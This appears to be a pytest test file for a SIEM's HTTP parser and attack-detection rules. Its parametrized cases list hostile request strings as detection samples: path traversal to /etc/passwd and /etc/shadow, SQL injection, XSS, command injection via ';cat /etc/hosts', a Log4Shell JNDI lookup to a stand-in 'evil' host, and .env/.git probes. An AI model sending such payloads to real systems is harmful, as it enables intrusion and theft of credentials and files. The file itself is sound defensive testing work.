import time

import pytest

from my_siem.wire.http import HttpRequest, match_rules, parse_request, parse_response


def get(target: str, agent: str = "curl/8.5.0") -> bytes:
    return (
        f"GET {target} HTTP/1.1\r\nHost: example.org\r\n"
        f"User-Agent: {agent}\r\nAccept: */*\r\n\r\n"
    ).encode()


def test_parses_a_request_and_its_headers() -> None:
    req = parse_request(get("/search?q=1"))

    assert req == HttpRequest("GET", "/search?q=1", "1.1", "example.org", "curl/8.5.0")
    assert req.path == "/search"


@pytest.mark.parametrize(
    "payload", [b"", b"\x16\x03\x01\x02\x00", b"SSH-2.0-OpenSSH\r\n", b"GET /\r\n"]
)
def test_other_payloads_are_not_requests(payload: bytes) -> None:
    assert parse_request(payload) is None


def test_parses_the_status_of_a_response() -> None:
    assert parse_response(b"HTTP/1.1 404 Not Found\r\n") == 404
    assert parse_response(b"<html>HTTP/1.1 200 OK") is None


@pytest.mark.parametrize(
    ("target", "agent", "rule"),
    [
        ("/../../etc/passwd", "curl", "path_traversal"),
        ("/%2e%2e/%2e%2e/etc/shadow", "curl", "path_traversal"),
        ("/item?id=1+UNION+SELECT+password+FROM+users", "curl", "sql_injection"),
        ("/item?id=1+union/**/all+select+1", "curl", "sql_injection"),
        ("/item?id=1+union/*a*b*//**/select+1", "curl", "sql_injection"),
        ("/login?u=admin'+or+'1'='1", "curl", "sql_injection"),
        ("/q?s=%3Cscript%3Ealert(1)%3C/script%3E", "curl", "xss"),
        ("/ping?h=127.0.0.1;cat+/etc/hosts", "curl", "command_injection"),
        ("/?x=${jndi:ldap://evil/a}", "curl", "log4shell"),
        ("/", "${jndi:ldap://evil/a}", "log4shell"),
        ("/.env", "curl", "sensitive_file"),
        ("/.git/config", "curl", "sensitive_file"),
        ("/wp-login.php", "curl", "admin_probe"),
        ("/", "Mozilla/5.0 (compatible; Nmap Scripting Engine)", "scanner_user_agent"),
        ("/", "sqlmap/1.7", "scanner_user_agent"),
    ],
)
def test_attack_patterns_are_matched(target: str, agent: str, rule: str) -> None:
    req = parse_request(get(target, agent))
    assert req is not None
    assert rule in match_rules(req)


@pytest.mark.parametrize(
    "target", ["/", "/index.html", "/search?q=select+a+union", "/blog/2026/11/"]
)
def test_ordinary_requests_match_no_rule(target: str) -> None:
    req = parse_request(get(target, "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0"))
    assert req is not None
    assert match_rules(req) == []


@pytest.mark.parametrize("repeated", ["*//*", "/**/", "union/*", "+", "' or "])
def test_a_request_cannot_make_the_rules_run_for_long(repeated: str) -> None:
    start = time.perf_counter()
    match_rules(HttpRequest("GET", "union/*" + repeated * 120, "1.1"))
    assert time.perf_counter() - start < 1
